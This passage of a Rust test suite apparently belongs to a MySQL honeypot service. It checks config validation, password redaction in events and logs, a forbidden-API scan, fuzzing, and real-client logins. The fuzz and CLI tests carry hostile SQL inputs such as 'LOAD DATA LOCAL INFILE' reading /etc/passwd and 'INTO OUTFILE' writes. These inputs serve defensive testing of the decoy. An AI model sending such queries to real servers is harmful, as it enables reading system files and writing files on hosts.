    configure_my(&mut config, variant);
    edit(&mut config);
    let decoy = fleet.decoy_with(&fleet.decoy, DECOY_IP, my_surfaces());
    fleet.write(
        &dir.path().join("desired.json"),
        &fleet.state(1, vec![decoy]),
    );
    rsh_farm::check::check(&config, Arc::new(SystemEnv::new())).await
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn check_builds_both_descriptors_and_refuses_missing_documents() {
    for variant in [Variant::A, Variant::B] {
        let report = check_with(variant, |_| {}).await;
        assert!(report.ok, "{variant:?}: {report:#?}");
        assert_eq!(report.decoys[0].endpoints.len(), 1);
    }
    let detail = |r: &rsh_farm::check::CheckReport| {
        assert!(!r.ok, "{r:#?}");
        r.decoys[0].detail.clone().unwrap_or_default()
    };
    let r = check_with(Variant::A, |c| {
        c.catalog.descriptors.remove("mysql");
    })
    .await;
    let d = detail(&r);
    assert!(
        d.contains("mysql/illustrative-gateway") && d.contains("not in the catalogue"),
        "{d}"
    );
    let r = check_with(Variant::A, |c| {
        c.catalog.descriptors.remove("mysql-dialect");
    })
    .await;
    assert!(detail(&r).contains("mysql-dialect/illustrative-my-dialect"));
    let r = check_with(Variant::B, |c| {
        if let Some(m) = c.catalog.descriptors.get_mut("mysql-persona") {
            m.clear();
        }
    })
    .await;
    assert!(detail(&r).contains("mysql-persona/illustrative-my-decoy-b"));
    // Persona A lists the ssl capability: without a TLS persona the decoy is refused.
    let r = check_with(Variant::A, |c| {
        c.catalog.tls_personas.clear();
    })
    .await;
    assert!(detail(&r).contains("illustrative-modern"));
}

// ---------------------------------------------------------------------------------------------
// Account passwords stay out of events and logs
// ---------------------------------------------------------------------------------------------

#[derive(Clone, Default)]
struct LogBuf(Arc<parking_lot::Mutex<Vec<u8>>>);

impl std::io::Write for LogBuf {
    fn write(&mut self, b: &[u8]) -> std::io::Result<usize> {
        self.0.lock().extend_from_slice(b);
        Ok(b.len())
    }

    fn flush(&mut self) -> std::io::Result<()> {
        Ok(())
    }
}

#[test]
fn account_passwords_never_reach_an_event_or_a_log_line() {
    let logs = LogBuf::default();
    let writer = logs.clone();
    let subscriber = tracing_subscriber::fmt()
        .with_max_level(tracing::Level::TRACE)
        .with_ansi(false)
        .with_writer(move || writer.clone())
        .finish();
    let rt = tokio::runtime::Builder::new_current_thread()
        .enable_all()
        .build()
        .unwrap_or_else(|e| panic!("{e}"));
    keep_tracing_general();
    let payloads = tracing::subscriber::with_default(subscriber, || {
        rt.block_on(async {
            let mut farm = my_farm(Variant::A).await;
            let addr = farm.addr(DECOY_IP, MY);
            let (mut c, l) = MyConn::open(addr, true, APPUSER.0, APPUSER.1, None).await;
            assert!(l.ok, "{l:?}");
            let _ = c
                .query(&format!(
                    "ALTER USER 'appuser'@'%' IDENTIFIED BY '{}'",
                    APPUSER.1
                ))
                .await;
            let _ = c
                .query(&format!("SELECT \"{}\", '{}'", LEGACY.1, SHAUSER.1))
                .await;
            c.quit().await;
            let (_c, l) = MyConn::open(addr, true, APPUSER.0, "nope", None).await;
            assert!(!l.ok);
            let (mut c, l) = MyConn::open(addr, false, CLEARUSER.0, CLEARUSER.1, None).await;
            assert!(l.ok, "{l:?}");
            c.quit().await;
            // An account's password typed for another account, and as an attribute.
            let mut c = MyConn::connect(addr).await;
            c.starttls().await;
            let l = c
                .login_with(
                    SHAUSER.0,
                    APPUSER.1,
                    Some(LEGACY.1),
                    &[("program_name", CLEARUSER.1)],
                )
                .await;
            assert!(!l.ok, "{l:?}");
            let v = farm.wait_summaries(4).await;
            // The password written in ALTER USER is a credential of its own (nothing was
            // checked, hence refused), once, and the engine cuts the literal out of the
            // statement itself, with its own marker.
            let written: Vec<&Value> = of_dataset(&v, "rshoney.credential")
                .into_iter()
                .filter(|e| str_at(e, "/rshoney/credential/mechanism") == "mysql_statement")
                .collect();
            assert_eq!(written.len(), 1, "{v:?}");
            assert_eq!(str_at(written[0], "/user/name"), APPUSER.0, "{v:?}");
            assert_eq!(
                str_at(written[0], "/rshoney/credential/secret/state"),
                "redacted"
            );
            assert_eq!(
                str_at(written[0], "/rshoney/credential/password_path"),
                "statement"
            );
            assert!(
                commands(&v, "ALTER USER").first().is_some_and(|e| str_at(
                    e,
                    "/process/command_line"
                )
                .contains("'<redacted>'")),
                "{v:?}"
            );
            let p = raw_payloads(&farm);
            farm.stop().await;
            p
        })
    });
    let log_text = String::from_utf8_lossy(&logs.0.lock()).into_owned();
    assert!(!payloads.is_empty());
    for pass in [APPUSER.1, LEGACY.1, CLEARUSER.1, SHAUSER.1] {
        for p in &payloads {
            assert!(!p.contains(pass), "{pass} in an event: {p}");
        }
        assert!(!log_text.contains(pass), "{pass} in the logs");
    }
}

// ---------------------------------------------------------------------------------------------
// The service touches nothing on the host
// ---------------------------------------------------------------------------------------------

/// The shared modules the SQL services are built from.
const SQL_SHARED_HELPERS: [&str; 8] = [
    "sqlcommon.rs",
    "credentials.rs",
    "pump.rs",
    "tls.rs",
    "descriptor.rs",
    "facts.rs",
    "text.rs",
    "auth.rs",
];

/// The MySQL service (and the helpers it shares with PostgreSQL) never open connections,
/// files or processes on the host.
#[test]
fn mysql_sources_open_nothing_on_the_host() {
    let root = crate_dir().join("src/services");
    let forbidden = [
        "TcpStream",
        "TcpSocket",
        "UdpSocket",
        "tokio::net",
        "std::net::Tcp",
        "reqwest",
        "std::process",
        "tokio::process",
        "Command::new",
        "std::fs",
        "tokio::fs",
        "File::open",
        "File::create",
        "OpenOptions",
    ];
    let mut files: Vec<std::path::PathBuf> = std::fs::read_dir(root.join("mysql"))
        .unwrap_or_else(|e| panic!("{e}"))
        .flatten()
        .map(|e| e.path())
        .filter(|p| p.extension().and_then(|e| e.to_str()) == Some("rs"))
        .collect();
    // The shared helpers the SQL services call (`crate::shared::sqlcommon` and what it
    // re-exports).
    for shared in SQL_SHARED_HELPERS {
        files.push(root.join("../shared").join(shared));
    }
    for path in &files {
        let text = std::fs::read_to_string(path).unwrap_or_else(|e| panic!("{e}"));
        for (n, line) in text
            .lines()
            .take_while(|l| !l.contains("#[cfg(test)]"))
            .enumerate()
        {
            let code = line.split("//").next().unwrap_or("");
            for f in forbidden {
                assert!(
                    !code.contains(f),
                    "{}:{}: {f}",
                    path.display(),
                    n.saturating_add(1)
                );
            }
        }
    }
    assert!(files.len() >= 12, "{files:?}");
}

// ---------------------------------------------------------------------------------------------
// Arbitrary bytes
// ---------------------------------------------------------------------------------------------

fn packet(seq: u8, payload: &[u8]) -> Vec<u8> {
    let len = payload.len();
    let mut v = vec![len as u8, (len >> 8) as u8, (len >> 16) as u8, seq];
    v.extend_from_slice(payload);
    v
}

fn hostile_input() -> impl Strategy<Value = Vec<u8>> {
    let hello = {
        let mut p = CLIENT_CAPS.to_le_bytes().to_vec();
        p.extend_from_slice(&16_777_216u32.to_le_bytes());
        p.push(255);
        p.extend_from_slice(&[0; 23]);
        p.extend_from_slice(b"clearuser\0");
        p.push(16);
        p.extend_from_slice(b"clear-text-pass\0");
        p.extend_from_slice(b"mysql_clear_password\0");
        p.push(0);
        packet(1, &p)
    };
    let clear_login = hello.clone();
    let ssl_request = {
        let mut p = (CLIENT_CAPS | caps::SSL).to_le_bytes().to_vec();
        p.extend_from_slice(&16_777_216u32.to_le_bytes());
        p.push(255);
        p.extend_from_slice(&[0; 23]);
        packet(1, &p)
    };
    prop_oneof![
        prop::collection::vec(any::<u8>(), 0..2048),
        (
            prop::sample::select(vec![
                hello.clone(),
                ssl_request.clone(),
                clear_login.clone(),
                [
                    clear_login.clone(),
                    packet(0, b"\x03LOAD DATA LOCAL INFILE '/etc/passwd' INTO TABLE t")
                ]
                .concat(),
                [
                    clear_login.clone(),
                    packet(0, b"\x03SELECT 1 INTO OUTFILE '/tmp/x'")
                ]
                .concat(),
                [clear_login.clone(), packet(0, b"\x16SELECT ?")].concat(),
                [clear_login.clone(), vec![0xff, 0xff, 0xff, 0x00]].concat(),
                [clear_login.clone(), packet(0, b"\x11")].concat(),
            ]),
            prop::collection::vec(any::<u8>(), 0..768),
        )
            .prop_map(|(head, tail)| [head, tail].concat()),
        prop::collection::vec(any::<u8>(), 0..1024).prop_map(move |tail| {
            let mut v = ssl_request.clone();
            v.extend([
                0x16, 0x03, 0x01, 0x02, 0x00, 0x01, 0x00, 0x01, 0xfc, 0x03, 0x03,
            ]);
            v.extend(tail);
            v
        }),
    ]
}

#[test]
fn arbitrary_bytes_never_panic_and_end_within_the_limits() {
    let rt = tokio::runtime::Builder::new_multi_thread()
        .worker_threads(4)
        .enable_all()
        .build()
        .unwrap_or_else(|e| panic!("{e}"));
    let front = Arc::new(ChannelFrontend::new(64));
    let farm = rt.block_on(Farm::start(FarmOpts {
        frontend: Some(front.clone()),
        configure: Some(Box::new(|c: &mut NodeConfig, _| {
            configure_my(c, Variant::A);
            c.limits.max_session_ms = 5_000;
        })),
        decoys_from: Some(Box::new(|f: &Fleet| {
            vec![f.decoy_with(&f.decoy, DECOY_IP, my_surfaces())]
        })),
        ..FarmOpts::default()
    }));
    let counter = AtomicU32::new(1);
    let mut runner = TestRunner::new(Config {
        cases: 64,
        failure_persistence: None,
        ..Config::default()
    });
    let ep = Endpoint::tcp(decoy_addr(DECOY_IP, MY));
    let result = runner.run(&hostile_input(), |bytes| {
        let n = counter.fetch_add(1, Ordering::SeqCst);
        let peer = SocketAddr::new(
            IpAddr::V4(Ipv4Addr::from(0x0a30_0000 + n)),
            u16::try_from(20_000 + n % 40_000).unwrap_or(20_000),
        );
        rt.block_on(async {
            let mut io = front
                .connect(peer, ep, 64 * 1024)
                .await
                .ok_or_else(|| TestCaseError::fail("endpoint not served"))?;
            let mut buf = [0u8; 4096];
            // The greeting first.
            let _ = tokio::time::timeout(Duration::from_secs(5), io.read(&mut buf)).await;
            let _ = io.write_all(&bytes).await;
            let _ = io.shutdown().await;
            let ended = tokio::time::timeout(Duration::from_secs(20), async {
                let mut total = 0usize;
                loop {
                    match io.read(&mut buf).await {
                        Ok(0) | Err(_) => break total,
                        Ok(k) => total = total.saturating_add(k),
                    }
                }
            })
            .await;
            prop_assert!(ended.is_ok(), "session did not end for {:?}", bytes);
            if let Ok(total) = ended {
                prop_assert!(total < 1 << 20, "{total} bytes of replies");
            }
            let ip = peer.ip().to_string();
            let mut found = false;
            for _ in 0..400 {
                let v = farm.event_values();
                if summaries(&v).iter().any(|e| {
                    e.pointer("/source/ip").and_then(|x| x.as_str()) == Some(ip.as_str())
                        && e.pointer("/source/port").and_then(Value::as_u64)
                            == Some(u64::from(peer.port()))
                }) {
                    found = true;
                    break;
                }
                tokio::time::sleep(Duration::from_millis(25)).await;
            }
            prop_assert!(found, "no summary for {peer} after {:?}", bytes);
            Ok(())
        })
    });
    if let Err(e) = result {
        panic!("{e}");
    }
    let events = farm.event_values();
    assert_events_valid(&events);
    let metrics = farm.node().metrics_text();
    assert!(
        metrics.contains("rsh_farm_sessions_panicked 0"),
        "{metrics}"
    );
    let mut farm = farm;
    let report = rt.block_on(farm.stop());
    assert!(report.drained, "{report:?}");
}

// ---------------------------------------------------------------------------------------------
// A real client
// ---------------------------------------------------------------------------------------------

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_mysql_family_cli_logs_in_and_queries() {
    let Some((image, bin)) = find_cli().await else {
        eprintln!(
            "skipping: no Docker or no local MySQL-family CLI image (set RSH_FARM_MYSQL_IMAGE \
             and RSH_FARM_MYSQL_BIN, or build crates/rsh-proto-mysql/tests/docker)"
        );
        return;
    };
    let mut farm = my_farm(Variant::A).await;
    let port = farm.addr(DECOY_IP, MY).port();
    let pass = format!("-p{}", APPUSER.1);
    let (ok, out) = run_cli(
        &image,
        &bin,
        "ok",
        port,
        &[
            "-u",
            APPUSER.0,
            &pass,
            "--ssl",
            "--skip-ssl-verify-server-cert",
            "-N",
            "-B",
            "-e",
            "SELECT VERSION()",
        ],
    )
    .await;
    assert!(ok, "{out}");
    assert!(out.contains("7.3.0-illustrative-alpha"), "{out}");
    let (ok, out) = run_cli(
        &image,
        &bin,
        "infile",
        port,
        &[
            "-u",
            LEGACY.0,
            &format!("-p{}", LEGACY.1),
            "--skip-ssl",
            "--local-infile=1",
            "-e",
            "LOAD DATA LOCAL INFILE '/etc/hostname' INTO TABLE t",
        ],
    )
    .await;
    assert!(!ok, "{out}");
    assert!(out.contains("local file transfer"), "{out}");
    let v = farm.wait_summaries(2).await;
    assert_events_valid(&v);
    assert_eq!(my_credentials(&v, "accepted").len(), 2, "{v:?}");
    assert!(
        of_dataset(&v, "rshoney.file").is_empty(),
        "the client sent a file: {v:?}"
    );
    farm.stop().await;
}

/// A connection string with more passwords than the engine reads in one string: the ones past
/// its reader have no credential event, so the events that keep the statement are counted and
/// marked.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn passwords_past_the_readers_limit_of_one_string_are_counted_and_marked() {
    let mut farm = my_farm(Variant::A).await;
    let addr = farm.addr(DECOY_IP, MY);
    let (mut c, l) = MyConn::open(addr, true, APPUSER.0, APPUSER.1, Some("app")).await;
    assert!(l.ok, "{l:?}");
    let keys: Vec<String> = (0..80).map(|i| format!("pwd=Qz{i:02}")).collect();
    let _ = c.query(&format!("SELECT '{}'", keys.join(";"))).await;
    c.quit().await;
    drop(c);
    let v = farm.wait_summaries(1).await;
    assert_events_valid(&v);
    let reported = of_dataset(&v, "rshoney.credential")
        .iter()
        .filter(|e| str_at(e, "/rshoney/credential/mechanism") == "mysql_statement")
        .count();
    assert_eq!(reported, 64);
    let counted: Vec<&Value> = v
        .iter()
        .filter(|e| e.to_string().contains("\"passwords_not_reported\":16"))
        .collect();
    assert!(!counted.is_empty(), "{v:?}");
    for e in counted {
        assert!(e.to_string().contains("\"access\":\"credential\""), "{e}");
    }
    farm.stop().await;
}
